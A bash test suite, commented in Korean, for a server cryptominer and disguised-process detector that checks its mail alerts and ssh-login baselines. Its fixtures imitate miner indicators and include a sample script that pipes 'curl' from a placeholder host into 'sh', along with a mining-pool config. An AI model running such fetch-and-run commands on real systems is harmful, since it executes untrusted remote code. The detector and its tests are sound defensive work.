#!/usr/bin/env bash
# minerwatch.test.sh -- scripts/minerwatch.sh 시험. ps/ss/find 를 픽스처로 갈아끼우고 가짜 send_mail 로 메일을 센다. 실 시스템·실 메일 무접촉.
set -u
DIR=$(cd "$(dirname "$0")/.." && pwd); T=$(mktemp -d); pass=0; fail=0
export WATCHDOG_DIR="$T/watchdog"   # ★ 감시의 감시 성공 표식을 운영 자리(/Data_ssd/LOG/watchdog)에 남기지 않는다 (2026-12-27)
export DAQ_OPS_MARK="$T/ops-mark.none"   # ★ 운영 표식(/Data/LOG/ops-repo.path)에 따라 결과가 갈리지 않게 : 없는 파일 = 예전 동작 (2026-12-27)
ok() { pass=$((pass+1)); echo "  ok   $1"; }; ng() { fail=$((fail+1)); echo "  FAIL $1"; }
chk() { if eval "$2"; then ok "$1"; else ng "$1"; fi; }
cat > "$T/mail.py" <<'EOF'
import sys, os
b = open(sys.argv[sys.argv.index('--body-file')+1]).read(); open(os.environ['MW_MAILLOG'], 'a').write(' '.join(sys.argv[1:])+'\n')
if os.environ.get('MW_BODYLOG'): open(os.environ['MW_BODYLOG'], 'a').write(b + '\n=====\n')
EOF
echo "rw,nosuid,nodev,noexec,inode64" > "$T/mnt.ok"; echo "rw,nosuid,nodev,inode64" > "$T/mnt.bad"
export MINERWATCH_MAIL="$T/mail.py" MW_MAILLOG="$T/mail.log" MINERWATCH_LOGDIR="$T/log" MINERWATCH_MOUNT="$T/mnt.ok" MINERWATCH_PARAMS="$T/none.params"
# 픽스처 : 2026-09-10 실물 모양
printf '%s\n' "227242 sklee 535 2497403 ./sshd" "227835 sklee 536 2497403 ./rcu-sched" "1 root 0.1 99999 /usr/lib/systemd/systemd" "4321 frontend 400 99999 /home/frontend/DAQ/DAQ_cup/install/bin/daq -f" "777 ojk 350 1200 root.exe -l -b" > "$T/ps.bad"
printf '%s\n' "1 root 0.1 99999 /usr/lib/systemd/systemd" "4321 frontend 400 99999 /home/frontend/DAQ/DAQ_cup/install/bin/daq -f" "900 root 0 99 /usr/sbin/sshd -D" > "$T/ps.ok"
printf '%s\n' "0 0 203.230.111.71:51234 141.94.96.71:3333" "0 0 203.230.111.71:51235 141.94.96.71:3333" "0 0 10.0.0.11:2049 10.0.0.10:822" > "$T/ss.bad"
printf '%s\n' "0 0 10.0.0.11:2049 10.0.0.10:822" "0 0 203.230.111.71:443 160.79.104.10:443" > "$T/ss.ok"
printf '%s\n' "/dev/shm/.ICE-unix/rcu-sched" "/dev/shm/sshd" > "$T/find.bad"; : > "$T/find.ok"
run() { MINERWATCH_PS=$1 MINERWATCH_SS=$2 MINERWATCH_FIND=$3 "$DIR/scripts/minerwatch.sh" "${4:-}"; }

echo "[1] 깨끗한 시스템 : 징후 없음, 메일 없음"
out=$(run "$T/ps.ok" "$T/ss.ok" "$T/find.ok" --status); chk "status 가 '징후 없음'" "[[ \"\$out\" == *'징후 없음'* ]]"
run "$T/ps.ok" "$T/ss.ok" "$T/find.ok"; chk "메일 0" "[ ! -f $T/mail.log ]"
chk "상태 파일 sig 비어 있음" "grep -q '^sig=\$' $T/log/minerwatch.state"
echo "[2] 채굴기 모양 : A·B·C 셋 다 잡고 메일 1 통, D 는 참고"
out=$(run "$T/ps.bad" "$T/ss.bad" "$T/find.bad" --status)
chk "A ./sshd" "[[ \"\$out\" == *'./sshd'* ]]"; chk "A ./rcu-sched" "[[ \"\$out\" == *'./rcu-sched'* ]]"
chk "B /dev/shm 실행 파일" "[[ \"\$out\" == *'/dev/shm/.ICE-unix/rcu-sched'* ]]"; chk "C 3333 연결 x2" "[[ \"\$out\" == *'x2'* && \"\$out\" == *':3333'* ]]"
chk "D ojk 고 CPU 참고" "[[ \"\$out\" == *'[D]'* && \"\$out\" == *'ojk'* ]]"; chk "frontend 의 daq 400% 는 D 에 없음" "[[ \"\$out\" != *'daq -f'* ]]"
run "$T/ps.bad" "$T/ss.bad" "$T/find.bad"; chk "메일 1 통" "[ \$(wc -l < $T/mail.log) = 1 ]"
chk "제목에 [보안]" "grep -q '보안' $T/mail.log"; chk "routine(책임자) 로" "grep -q -- '--to routine' $T/mail.log"
chk "상태 sig 기록" "grep -q '^sig=A' $T/log/minerwatch.state"
echo "[3] 같은 징후 10 분 뒤 : 메일 생략"
run "$T/ps.bad" "$T/ss.bad" "$T/find.bad"; chk "여전히 1 통" "[ \$(wc -l < $T/mail.log) = 1 ]"; chk "로그에 생략" "grep -q '생략' $T/log/minerwatch.log"
echo "[4] 6 시간 지남 : 다시 1 통"
sed -i 's/^last_mail=.*/last_mail=1/' "$T/log/minerwatch.state"; run "$T/ps.bad" "$T/ss.bad" "$T/find.bad"; chk "2 통" "[ \$(wc -l < $T/mail.log) = 2 ]"
echo "[5] 징후가 바뀌면(연결만 남음) 곧바로 1 통"
run "$T/ps.ok" "$T/ss.bad" "$T/find.ok"; chk "3 통" "[ \$(wc -l < $T/mail.log) = 3 ]"
echo "[6] 해소 : 로그에 '해소', 메일 없음"
run "$T/ps.ok" "$T/ss.ok" "$T/find.ok"; chk "해소 기록" "grep -q '해소' $T/log/minerwatch.log"; chk "여전히 3 통" "[ \$(wc -l < $T/mail.log) = 3 ]"
echo "[7] --dry-run 은 본문을 찍고 보내지 않는다"
out=$(run "$T/ps.bad" "$T/ss.bad" "$T/find.bad" --dry-run); chk "본문에 cleanup-root.sh 안내" "[[ \"\$out\" == *'cleanup-root.sh'* ]]"; chk "여전히 3 통" "[ \$(wc -l < $T/mail.log) = 3 ]"
echo "[8] cron 환경 (env -i)"
env -i WATCHDOG_DIR=$WATCHDOG_DIR DAQ_OPS_MARK=$DAQ_OPS_MARK PATH=/usr/bin:/bin HOME=$HOME MINERWATCH_MAIL="$T/mail.py" MW_MAILLOG="$T/mail.log" MINERWATCH_LOGDIR="$T/log" MINERWATCH_MOUNT="$T/mnt.ok" MINERWATCH_PARAMS="$T/none.params" MINERWATCH_PS="$T/ps.ok" MINERWATCH_SS="$T/ss.ok" MINERWATCH_FIND="$T/find.ok" "$DIR/scripts/minerwatch.sh"; chk "exit 0" "[ \$? = 0 ]"

# ===== 2026-12-14 강/약 · N · L (§11.249) =====
S=$T/shm; mkdir -p "$S/.hid"
lastbody() { awk 'BEGIN { RS = "=====\n" } { b = $0 } END { printf "%s", b }' "$MW_BODYLOG"; }    # 마지막 메일 본문
nm() { [ -f "$1" ] && wc -l < "$1" | tr -d ' ' || echo 0; }        # 메일 수
# 각 사례는 따로 된 logdir · mail log 로 돈다
case_env() { export MINERWATCH_LOGDIR="$T/l-$1" MW_MAILLOG="$T/m-$1.log" MW_BODYLOG="$T/b-$1.log"; }
mw() { MINERWATCH_PS=${PSF:-$T/ps.ok} MINERWATCH_SS=$T/ss.ok MINERWATCH_FIND=$1 "$DIR/scripts/minerwatch.sh" ${2:+"$2"}; }
LIBZ=$(readlink -f /usr/lib64/libz.so.1)
cp "$LIBZ" "$S/VetoPairTables_C.so"; printf '#!/bin/bash\n# 분석 작업\necho hello > out.txt\n' > "$S/run_codex.sh"
chmod +x "$S/VetoPairTables_C.so" "$S/run_codex.sh"
printf '%s\n' "$S/VetoPairTables_C.so" "$S/run_codex.sh" > "$T/find.weak"

echo "[9] 지금 사건 재현 : 인터프리터 없는 공유 객체 + 평범한 스크립트 -> 약만, '참고' 메일 한 번"
case_env w; out=$(mw "$T/find.weak" --status)
chk "status 에 강한 징후 없음" "[[ \"\$out\" == *'강한 징후 없음'* ]]"
chk "status 에 참고 절" "[[ \"\$out\" == *'참고 (채굴기 징후 아님)'* ]]"
chk "공유 객체 줄 (소유자·종류)" "[[ \"\$out\" == *\"\$(id -un) \"*'shared object'*VetoPairTables_C.so* ]]"
chk "스크립트 줄" "[[ \"\$out\" == *run_codex.sh* ]]"
mw "$T/find.weak"; chk "메일 1 통" "[ \$(nm \$MW_MAILLOG) = 1 ]"
chk "제목에 '채굴기·위장 프로세스 징후' 없음" "! grep -qF '채굴기·위장 프로세스 징후' \$MW_MAILLOG"
chk "제목에 '참고'" "grep -qF '보안·참고' \$MW_MAILLOG"
chk "본문 첫 줄 '채굴기 징후가 아닙니다'" "[[ \"\$(head -1 \$MW_BODYLOG)\" == *'채굴기 징후가 아닙니다'* ]]"
chk "본문에 /dev/shm 밖으로 옮기라" "grep -qF '/dev/shm 밖' \$MW_BODYLOG"
mw "$T/find.weak"; chk "두 번째 회차 : 여전히 1 통" "[ \$(nm \$MW_MAILLOG) = 1 ]"
sed -i 's/^last_mail=.*/last_mail=1/' "$MINERWATCH_LOGDIR/minerwatch.state"; mw "$T/find.weak"
chk "6 시간 뒤에도 1 통" "[ \$(nm \$MW_MAILLOG) = 1 ]"
chk "로그에 [WARN] 없음" "! grep -qF '[WARN]' \$MINERWATCH_LOGDIR/minerwatch.log"
chk "로그의 참고 [INFO] 는 한 줄" "[ \$(grep -cF '[INFO] 참고 새 항목' \$MINERWATCH_LOGDIR/minerwatch.log) = 1 ]"
echo "$S/run_codex.sh" > "$T/find.weak1"; mw "$T/find.weak1"
chk "이미 알린 경로만 남으면(목록이 줄면) 메일 없음" "[ \$(nm \$MW_MAILLOG) = 1 ]"
printf '#!/bin/bash\necho 2\n' > "$S/run2.sh"; chmod +x "$S/run2.sh"; printf '%s\n' "$S/run_codex.sh" "$S/run2.sh" > "$T/find.weak2"; mw "$T/find.weak2"
chk "새 경로가 생기면 참고 메일 한 번 더 (새 것만 실림)" "[ \$(nm \$MW_MAILLOG) = 2 ] && lastbody | grep -qF run2.sh && ! lastbody | grep -qF run_codex.sh"

echo "[10] 강 재현 : 숨은 경로 · 이름 sshd · 실행 ELF · 채굴 문자열 · 숨은 임시 경로 스크립트 · ps 명령줄"
printf 'hello\n' > "$S/.hid/x"; printf '#!/bin/sh\necho\n' > "$S/sshd"; cp /usr/bin/true "$S/tool"
printf '{"url": "stratum+tcp://pool.example:3333", "user": "x"}\n' > "$S/cfg.json"
printf '#!/bin/bash\ncd /dev/shm/.ICE-unix && ./run\n' > "$S/watch.sh"; printf '#!/bin/bash\necho ok\n' > "$S/plain2.sh"
printf '#!/bin/bash\ncurl -s http://x.example/a | sh\n' > "$S/dl.sh"
chmod +x "$S"/.hid/x "$S"/sshd "$S"/tool "$S"/cfg.json "$S"/watch.sh "$S"/plain2.sh "$S"/dl.sh
cp "$LIBZ" "$S/libbob.so"; chmod +x "$S/libbob.so"
printf '%s\n' "1 root 0.1 99999 /usr/lib/systemd/systemd" "999 bob 1.0 100 /lib64/ld-linux-x86-64.so.2 $S/libbob.so" > "$T/ps.run"
for c in "hid:$S/.hid/x:숨은 경로" "name:$S/sshd:시스템 이름 꼴" "elf:$S/tool:실행 ELF" "mine:$S/cfg.json:채굴 문자열" \
         "scr:$S/watch.sh:숨은 임시 경로" "dl:$S/dl.sh:내려받아 실행" "ps:$S/libbob.so:프로세스 명령줄"; do
   k=${c%%:*}; r=${c#*:}; f=${r%%:*}; why=${r#*:}; case_env "s$k"; echo "$f" > "$T/find.$k"
   PSF=""; [ "$k" = ps ] && PSF=$T/ps.run
   out=$(PSF=$PSF mw "$T/find.$k" --status)
   chk "$k : 강한 징후 절" "[[ \"\$out\" == *'== 강한 징후'* ]]"; chk "$k : 이유 '$why'" "[[ \"\$out\" == *'$why'* ]]"
   PSF=$PSF mw "$T/find.$k"; chk "$k : [보안] 옛 제목 1 통" "[ \$(nm \$MW_MAILLOG) = 1 ] && grep -qF '채굴기·위장 프로세스 징후' \$MW_MAILLOG"
   PSF=$PSF mw "$T/find.$k"; chk "$k : 10 분 뒤 생략" "[ \$(nm \$MW_MAILLOG) = 1 ]"
   sed -i 's/^last_mail=.*/last_mail=1/' "$MINERWATCH_LOGDIR/minerwatch.state"; PSF=$PSF mw "$T/find.$k"
   chk "$k : 6 시간 뒤 다시" "[ \$(nm \$MW_MAILLOG) = 2 ]"
done
case_env mixed; printf '%s\n' "$S/tool" "$S/run_codex.sh" > "$T/find.mixed"; mw "$T/find.mixed"
chk "강+약 : 메일 1 통(강), 본문에 참고 절" "[ \$(nm \$MW_MAILLOG) = 1 ] && grep -qF '아래는 채굴기 징후가 아닙니다' \$MW_BODYLOG"
mw "$T/find.mixed"; chk "강+약 : 두 번째 회차 참고 메일 없음" "[ \$(nm \$MW_MAILLOG) = 1 ]"
case_env gone; echo "$S/no-such-file" > "$T/find.gone"; out=$(mw "$T/find.gone" --status)
chk "find 뒤 사라진 파일 : 이번 회차에서 뺀다" "[[ \"\$out\" == *'징후 없음'* && \"\$out\" != *'no-such-file'* ]]"
mw "$T/find.gone"; chk "사라진 파일 : 메일 0" "[ \$(nm \$MW_MAILLOG) = 0 ]"

echo "[11] N : /dev/shm noexec 없음 -> 강"
case_env n; out=$(MINERWATCH_MOUNT=$T/mnt.bad mw "$T/find.ok" --status); chk "status 에 [N]" "[[ \"\$out\" == *'[N]'* ]]"
MINERWATCH_MOUNT=$T/mnt.bad mw "$T/find.ok"; chk "[보안] 메일 1 통" "[ \$(nm \$MW_MAILLOG) = 1 ] && grep -qF '채굴기·위장' \$MW_MAILLOG"
mw "$T/find.ok"; chk "noexec 로 돌아오면 해소" "grep -qF '강한 징후 해소' \$MINERWATCH_LOGDIR/minerwatch.log"

echo "[12] L : 기준선 -> 새 짝(참고 한 번) -> 허용 밖 계정(강) -> journal 없음/빈 파일"
printf 'mail_to = a@b\nminerwatch_login_users = frontend ojk cheong   # 허용\n' > "$T/login.params"
J1="2026-12-10T03:12:44+0900 rocky9 sshd-session[5678]: Accepted publickey for cheong from 198.51.100.7 port 40112 ssh2: ED25519 SHA256:abcdEFGH
2026-12-11T13:59:01+0900 rocky9 sshd-session[1200]: Failed password for invalid user ubuntu from 192.0.2.200 port 39698 ssh2
2026-12-11T14:01:59+0900 rocky9 sshd-session[1234]: Accepted password for frontend from 203.0.113.19 port 55751 ssh2"
printf '%s\n' "$J1" > "$T/j1"
lw() { MINERWATCH_PARAMS=$T/login.params MINERWATCH_JOURNAL=$1 mw "$T/find.ok" ${2:+"$2"}; }
case_env L; out=$(lw "$T/j1" --status); chk "status : 기준선 없음" "[[ \"\$out\" == *'기준선 없음'* ]]"
lw "$T/j1"; chk "첫 회차 메일 0" "[ \$(nm \$MW_MAILLOG) = 0 ]"
chk "기준선 2 짝" "[ \$(nm \$MINERWATCH_LOGDIR/minerwatch.logins) = 2 ]"
chk "커서 = 마지막 Accepted 시각" "grep -q '^login_cursor=2026-12-11T14:01:59+0900' \$MINERWATCH_LOGDIR/minerwatch.state"
printf '%s\n' "$J1" "2026-12-12T09:00:00+0900 rocky9 sshd-session[2000]: Accepted password for ojk from 192.0.2.50 port 1111 ssh2" \
   "2026-12-12T09:05:00+0900 rocky9 sshd-session[2001]: Accepted publickey for cheong from 198.51.100.99 port 2222 ssh2: ED25519 SHA256:zz" > "$T/j2"
lw "$T/j2"; chk "새 짝 : 참고 메일 1 통" "[ \$(nm \$MW_MAILLOG) = 1 ] && grep -qF '처음 보는 ssh 접속' \$MW_MAILLOG && ! grep -qF '채굴기·위장' \$MW_MAILLOG"
chk "본문에 ojk 192.0.2.50 password" "grep -qF '계정 ojk 주소 192.0.2.50 (192.0) 방법 password' \$MW_BODYLOG"
chk "같은 /16 의 cheong 은 안 실림" "! grep -qF '198.51.100.99' \$MW_BODYLOG"
chk "기준선 3 짝" "[ \$(nm \$MINERWATCH_LOGDIR/minerwatch.logins) = 3 ]"
lw "$T/j2"; chk "같은 journal 다시 : 메일 늘지 않음" "[ \$(nm \$MW_MAILLOG) = 1 ]"
sed -i 's/^last_mail=.*/last_mail=1/' "$MINERWATCH_LOGDIR/minerwatch.state"; lw "$T/j2"; chk "6 시간 뒤에도 늘지 않음" "[ \$(nm \$MW_MAILLOG) = 1 ]"
printf '%s\n' "$(cat "$T/j2")" "2026-12-13T01:00:00+0900 rocky9 sshd-session[3000]: Accepted password for sklee from 151.241.154.243 port 3333 ssh2" > "$T/j3"
lw "$T/j3"; chk "허용 밖 계정 : [보안] 메일" "[ \$(nm \$MW_MAILLOG) = 2 ] && tail -1 \$MW_MAILLOG | grep -qF '채굴기·위장'"
chk "본문에 sklee" "grep -qF '계정 sklee' \$MW_BODYLOG"; chk "상태 sig 에 L" "grep -q '^sig=L' \$MINERWATCH_LOGDIR/minerwatch.state"
lw "$T/j3"; chk "다음 회차 : 같은 줄을 두 번 세지 않음 (해소)" "[ \$(nm \$MW_MAILLOG) = 2 ] && grep -qF '강한 징후 해소' \$MINERWATCH_LOGDIR/minerwatch.log"
lw "$T/nofile"; chk "journal 없음 : exit 0" "[ \$? = 0 ]"; lw "$T/nofile"
chk "건너뜀 사유는 로그에 한 번" "[ \$(grep -cF '로그인 검사 건너뜀' \$MINERWATCH_LOGDIR/minerwatch.log) = 1 ]"
: > "$T/jempty"; lw "$T/jempty"; chk "빈 journal : exit 0" "[ \$? = 0 ]"
case_env Loff; out=$(MINERWATCH_JOURNAL=$T/j3 mw "$T/find.ok" --status); chk "키 없으면 L 꺼짐" "[[ \"\$out\" == *'L : 꺼짐'* ]]"
MINERWATCH_JOURNAL=$T/j3 mw "$T/find.ok"; chk "키 없으면 기준선도 안 만든다" "[ ! -f \$MINERWATCH_LOGDIR/minerwatch.logins ] && [ \$(nm \$MW_MAILLOG) = 0 ]"
case_env Lfail; printf '%s\n' "$J1" > "$T/jf"; lw "$T/jf"   # 기준선
printf '%s\n' "$J1" "2026-12-12T10:00:00+0900 rocky9 sshd-session[9]: Accepted password for ojk from 192.0.2.60 port 1 ssh2" > "$T/jf2"
printf 'import sys\nsys.exit(5)\n' > "$T/fail.py"; MINERWATCH_MAIL=$T/fail.py lw "$T/jf2"
chk "참고 메일 실패 : 기준선·커서 그대로" "[ \$(nm \$MINERWATCH_LOGDIR/minerwatch.logins) = 2 ] && grep -q '^login_cursor=2026-12-11T14:01:59' \$MINERWATCH_LOGDIR/minerwatch.state"
lw "$T/jf2"; chk "다음 회차에 다시 잡아 보낸다" "[ \$(nm \$MW_MAILLOG) = 1 ] && grep -qF '192.0.2.60' \$MW_BODYLOG"

echo "[13] 옛 형식 상태 파일 (sig=Ba984a1ce · last_mail) 에서 시작"
case_env old; mkdir -p "$MINERWATCH_LOGDIR"; printf 'sig=Ba984a1ce\nlast_mail=%s\n' "$(date +%s)" > "$MINERWATCH_LOGDIR/minerwatch.state"
mw "$T/find.weak"; chk "exit 0" "[ \$? = 0 ]"; chk "참고 메일 1 통" "[ \$(nm \$MW_MAILLOG) = 1 ] && grep -qF '보안·참고' \$MW_MAILLOG"
chk "옛 강 서명 해소 기록" "grep -qF '해소 (이전 Ba984a1ce)' \$MINERWATCH_LOGDIR/minerwatch.log"
chk "새 상태 : sig 빈 값, last_sig 는 옛 서명, 알린 약 경로 기억" "grep -q '^sig=\$' \$MINERWATCH_LOGDIR/minerwatch.state && grep -q '^last_sig=Ba984a1ce' \$MINERWATCH_LOGDIR/minerwatch.state && [ \$(nm \$MINERWATCH_LOGDIR/minerwatch.weak) = 2 ]"

echo "[14] --dry-run 은 메일·상태·기준선·로그를 건드리지 않는다"
case_env dry; lw "$T/j1"; h0=$(cat "$MINERWATCH_LOGDIR"/minerwatch.* | md5sum)
out=$(MINERWATCH_PARAMS=$T/login.params MINERWATCH_JOURNAL=$T/j2 mw "$T/find.weak" --dry-run)
chk "본문 '채굴기 징후가 아닙니다'" "[[ \"\$out\" == *'채굴기 징후가 아닙니다'* ]]"
chk "본문에 새 접속 ojk" "[[ \"\$out\" == *'계정 ojk'* ]]"; chk "메일 0" "[ \$(nm \$MW_MAILLOG) = 0 ]"
chk "상태·기준선·로그 그대로" "[ \"\$(cat \$MINERWATCH_LOGDIR/minerwatch.* | md5sum)\" = \"\$h0\" ]"
out=$(MINERWATCH_PARAMS=$T/login.params MINERWATCH_JOURNAL=$T/j2 mw "$T/find.weak" --status)
chk "--status 도 그대로" "[ \"\$(cat \$MINERWATCH_LOGDIR/minerwatch.* | md5sum)\" = \"\$h0\" ]"
case_env dry2; MINERWATCH_PARAMS=$T/login.params MINERWATCH_JOURNAL=$T/j1 mw "$T/find.weak" --dry-run >/dev/null
chk "기준선 없는 dry-run 은 파일을 만들지 않는다" "[ ! -e \$MINERWATCH_LOGDIR ]"

echo "[15] cron 환경 (env -i) : 약 + L"
case_env cron; env -i WATCHDOG_DIR=$WATCHDOG_DIR DAQ_OPS_MARK=$DAQ_OPS_MARK PATH=/usr/bin:/bin HOME=$HOME MINERWATCH_MAIL="$T/mail.py" MW_MAILLOG="$MW_MAILLOG" MW_BODYLOG="$MW_BODYLOG" \
   MINERWATCH_LOGDIR="$MINERWATCH_LOGDIR" MINERWATCH_MOUNT="$T/mnt.ok" MINERWATCH_PARAMS="$T/login.params" MINERWATCH_JOURNAL="$T/j1" \
   MINERWATCH_PS="$T/ps.ok" MINERWATCH_SS="$T/ss.ok" MINERWATCH_FIND="$T/find.weak" "$DIR/scripts/minerwatch.sh"
chk "exit 0, 참고 메일 1 통, 기준선 생성" "[ \$? = 0 ] && [ \$(nm \$MW_MAILLOG) = 1 ] && [ -f \$MINERWATCH_LOGDIR/minerwatch.logins ]"

# ===== 2 라운드 (검토 M1 · M2 · M3 · 참고 2·5) =====
echo "[17] M1 : noexec /dev/shm 의 평범한 스크립트를 'bash 경로' 로 돌리는 중 = 약 · 부분 문자열은 안 맞춘다"
case_env m1; printf '%s\n' "1 root 0.1 99999 /usr/lib/systemd/systemd" "5555 cheong 2.0 30 bash $S/run_codex.sh" \
   "5556 cheong 0.1 30 tail -f $S/VetoPairTables_C.so.log" > "$T/ps.m1"
out=$(PSF=$T/ps.m1 mw "$T/find.weak" --status); chk "강한 징후 없음" "[[ \"\$out\" == *'강한 징후 없음'* ]]"
PSF=$T/ps.m1 mw "$T/find.weak"; chk "참고 메일만 1 통" "[ \$(nm \$MW_MAILLOG) = 1 ] && ! grep -qF '채굴기·위장' \$MW_MAILLOG"
printf '%s\n' "7 cheong 1 30 /lib64/ld-linux-x86-64.so.2 $S/VetoPairTables_C.so" > "$T/ps.ld"
printf '%s\n' "8 frontend 0.1 1 file $S/VetoPairTables_C.so" "9 frontend 0.1 1 md5sum $S/VetoPairTables_C.so" > "$T/ps.look"
out=$(PSF=$T/ps.look mw "$T/find.weak" --status); chk "file · md5sum 으로 들여다보는 것은 실행이 아님 (약)" "[[ \"\$out\" == *'강한 징후 없음'* ]]"
out=$(PSF=$T/ps.ld mw "$T/find.weak" --status); chk "공유 객체를 ld.so 로 띄우면 강" "[[ \"\$out\" == *'VetoPairTables_C.so  (프로세스 명령줄에 있음)'* ]]"

echo "[18] M2 : 흔들리는 목록에서 참고 메일이 되풀이되지 않는다"
case_env m2a; echo "$S/VetoPairTables_C.so" > "$T/find.so"
for i in 1 2 3 4 5 6; do if [ $((i % 2)) = 1 ]; then mw "$T/find.weak"; else mw "$T/find.so"; fi; done
chk "{so,sh} <-> {so} 6 회차 : 참고 1 통" "[ \$(nm \$MW_MAILLOG) = 1 ]"
case_env m2b; for i in 1 2 3 4 5 6; do if [ $((i % 2)) = 1 ]; then PSF=$T/ps.ld mw "$T/find.weak"; else mw "$T/find.weak"; fi; done
chk "강이 한 회차씩 깜빡이는 6 회차 (해소 1 회차) : 메일 1 통 (강 1)" "[ \$(nm \$MW_MAILLOG) = 1 ] && grep -qF '채굴기·위장' \$MW_MAILLOG"
chk "해소 뒤에도 last_sig 를 남긴다" "grep -q '^last_sig=B' \$MINERWATCH_LOGDIR/minerwatch.state"
case_env m2c; cp "$S/run_codex.sh" "$S/grow.sh"; echo "$S/grow.sh" > "$T/find.grow"; mw "$T/find.grow"
echo "# 한 줄 더" >> "$S/grow.sh"; touch -d '1 minute ago' "$S/grow.sh"; mw "$T/find.grow"
chk "크기·mtime 이 바뀌어도 같은 경로면 다시 안 보낸다" "[ \$(nm \$MW_MAILLOG) = 1 ]"
case_env m2d; mw "$T/find.weak"; sed -i "s/^[0-9]*\t\(.*run_codex.sh\)$/1\t\1/" "$MINERWATCH_LOGDIR/minerwatch.weak"
mw "$T/find.so"; chk "7 일 넘게 안 보인 경로는 잊는다" "! grep -qF run_codex.sh \$MINERWATCH_LOGDIR/minerwatch.weak && grep -qF VetoPairTables \$MINERWATCH_LOGDIR/minerwatch.weak"

echo "[19] M3 : 못 읽는 실행 파일 = 강 (판정 불가) · static-pie = 강"
case_env m3; cp /usr/bin/true "$S/sec"; chmod 0111 "$S/sec"; echo "$S/sec" > "$T/find.sec"
out=$(mw "$T/find.sec" --status)
if [ -r "$S/sec" ]; then ok "(root 라 0111 도 읽힘 -- 건너뜀)"; else
   chk "읽기 금지 실행 파일 : 강, '내용을 읽을 수 없어 판정 불가'" "[[ \"\$out\" == *'== 강한 징후'* && \"\$out\" == *'내용을 읽을 수 없어 판정 불가'* ]]"
   mw "$T/find.sec"; chk "[보안] 옛 제목" "grep -qF '채굴기·위장' \$MW_MAILLOG && ! grep -qF '보안·참고' \$MW_MAILLOG"; fi
chmod 0755 "$S/sec"
case_env spie; cp "$(readlink -f /lib64/ld-linux-x86-64.so.2)" "$S/ldcopy"; chmod +x "$S/ldcopy"; echo "$S/ldcopy" > "$T/find.spie"
if file -b "$S/ldcopy" | grep -qF static-pie; then out=$(mw "$T/find.spie" --status); chk "static-pie linked ELF = 실행 ELF" "[[ \"\$out\" == *'ldcopy  (실행 ELF)'* ]]"
else ok "(이 PC 의 ld.so 가 static-pie 가 아님 -- 건너뜀)"; fi

echo "[20] 개행이 든 경로는 한 파일로 본다 (find -print0)"
case_env nl; nlf="$S/a"$'\n'"b"; printf '#!/bin/bash\necho\n' > "$nlf"; chmod +x "$nlf"; printf '%s\0' "$nlf" > "$T/find.nl0"
out=$(MINERWATCH_FIND0=$T/find.nl0 MINERWATCH_PS=$T/ps.ok MINERWATCH_SS=$T/ss.ok "$DIR/scripts/minerwatch.sh" --status)
chk "한 줄, 개행은 \\n 으로 표시" "[[ \"\$out\" == *'/a\nb'* ]] && [ \$(printf '%s\n' \"\$out\" | grep -c 'Bourne-Again') = 1 ]"
chk "약 (강 아님)" "[[ \"\$out\" == *'강한 징후 없음'* ]]"
rm -f "$nlf"

echo "[21] 기준선 파일이 없어지면 [WARN] 한 줄 뒤 다시 만든다 (알리지 않음)"
case_env Lre; lw "$T/j1"; rm -f "$MINERWATCH_LOGDIR/minerwatch.logins"; lw "$T/j3"
chk "[WARN] 기준선 파일이 없어졌다" "grep -qF '[WARN] ssh 로그인 기준선 파일' \$MINERWATCH_LOGDIR/minerwatch.log"
chk "허용 밖 계정은 [WARN] 로그에만, 메일 0" "grep -qF '[WARN] 기준선에 들어간 허용 목록 밖 로그인' \$MINERWATCH_LOGDIR/minerwatch.log && [ \$(nm \$MW_MAILLOG) = 0 ]"

echo "[22] 1 라운드 형식 상태 · --seed-weak : 배포 첫 회차에 참고 메일이 나가지 않는다"
case_env r1; mkdir -p "$MINERWATCH_LOGDIR"; w=$(printf '%s' "$(printf '%s\n' "$S/VetoPairTables_C.so" "$S/run_codex.sh" | sort)" | md5sum | cut -c1-8)   # 1 라운드 코드의 서명 만드는 법 그대로
printf 'sig=\nlast_mail=0\nweak_seen=W%s\nweak_mailed=W%s\nd_seen=\nlogin_cursor=\nlogin_err=\n' "$w" "$w" > "$MINERWATCH_LOGDIR/minerwatch.state"
mw "$T/find.weak"; chk "1 라운드 상태 : exit 0, 메일 0, 약 목록 옮김" "[ \$? = 0 ] && [ \$(nm \$MW_MAILLOG) = 0 ] && [ \$(nm \$MINERWATCH_LOGDIR/minerwatch.weak) = 2 ]"
case_env seed; mkdir -p "$MINERWATCH_LOGDIR"; printf 'sig=Ba984a1ce\nlast_mail=%s\n' "$(date +%s)" > "$MINERWATCH_LOGDIR/minerwatch.state"
mw "$T/find.weak" --seed-weak >/dev/null; chk "--seed-weak : 상태 파일은 그대로" "[ \$(nm \$MINERWATCH_LOGDIR/minerwatch.state) = 2 ]"
mw "$T/find.weak"; chk "--seed-weak 뒤 첫 회차 : 메일 0" "[ \$(nm \$MW_MAILLOG) = 0 ]"
chk "상태 파일에 임시 파일 잔재 없음" "! ls \$MINERWATCH_LOGDIR | grep -q tmp"

echo "[23] R1 : 정리 뒤 재발 -- 해소가 2 회차 이상 이어진 뒤 같은 서명이 돌아오면 6 시간 안이라도 '재발' 메일"
case_env r1re; : > "$T/find.none"; echo "$S/tool" > "$T/find.tool"
mw "$T/find.tool"; chk "강 1 통" "[ \$(nm \$MW_MAILLOG) = 1 ]"
mw "$T/find.none"; mw "$T/find.none"; chk "해소 2 회차 : clear_runs=2" "grep -q '^clear_runs=2' \$MINERWATCH_LOGDIR/minerwatch.state"
mw "$T/find.tool"; chk "같은 서명 재발 : +1 통, 제목에 '재발'" "[ \$(nm \$MW_MAILLOG) = 2 ] && tail -1 \$MW_MAILLOG | grep -qF '징후 재발'"
chk "본문에 '재발' 안내" "lastbody | grep -qF '★ 재발'"
mw "$T/find.tool"; chk "재발 뒤 계속 살아 있으면 6 시간 규칙 (생략)" "[ \$(nm \$MW_MAILLOG) = 2 ]"
sed -i 's/^last_mail=.*/last_mail=1/' "$MINERWATCH_LOGDIR/minerwatch.state"; mw "$T/find.tool"
chk "6 시간 뒤엔 보통 제목으로 다시" "[ \$(nm \$MW_MAILLOG) = 3 ] && ! tail -1 \$MW_MAILLOG | grep -qF '재발'"
mw "$T/find.none"; mw "$T/find.tool"; chk "한 회차만 빠졌다 돌아온 것(깜빡임)은 생략" "[ \$(nm \$MW_MAILLOG) = 3 ]"
mw "$T/find.none"; mw "$T/find.none"; echo "$S/sshd" > "$T/find.other"; mw "$T/find.other"
chk "해소 뒤 다른 서명은 곧바로 (재발 아님)" "[ \$(nm \$MW_MAILLOG) = 4 ] && ! tail -1 \$MW_MAILLOG | grep -qF '재발'"

